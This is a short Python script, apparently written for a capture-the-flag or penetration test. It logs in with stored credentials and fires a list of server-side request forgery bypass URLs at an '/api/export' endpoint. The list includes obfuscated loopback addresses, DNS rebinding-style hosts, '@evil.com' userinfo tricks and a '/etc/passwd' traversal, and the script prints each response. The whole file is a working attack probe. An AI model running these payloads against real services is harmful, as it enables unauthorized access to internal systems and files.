from h import S, txt
import json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
tests = [
 "http://127.1:32200/", "http://0x7f000001:32200/", "http://2130706433:32200/",
 "http://127.0.0.1.nip.io:32200/", "http://localtest.me:32200/",
 "http://[::ffff:127.0.0.1]:32200/", "http://127.0.0.1:32200/api/health",
 "http://localhost.:32200/", "http://127.0.0.1:32200@evil.com/",
 "http://evil.com@127.0.0.1:32200/", "HTTP://127.0.0.1:32200/",
 "http://127.0.0.1:32200\t/", " http://127.0.0.1:32200/",
 "http://127.0.0.1:32200/../../etc/passwd",
]
for m2 in tests:
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":m2}),{"Content-Type":"application/json"})
    print(repr(m2), st, txt(bd)[:400]); print()
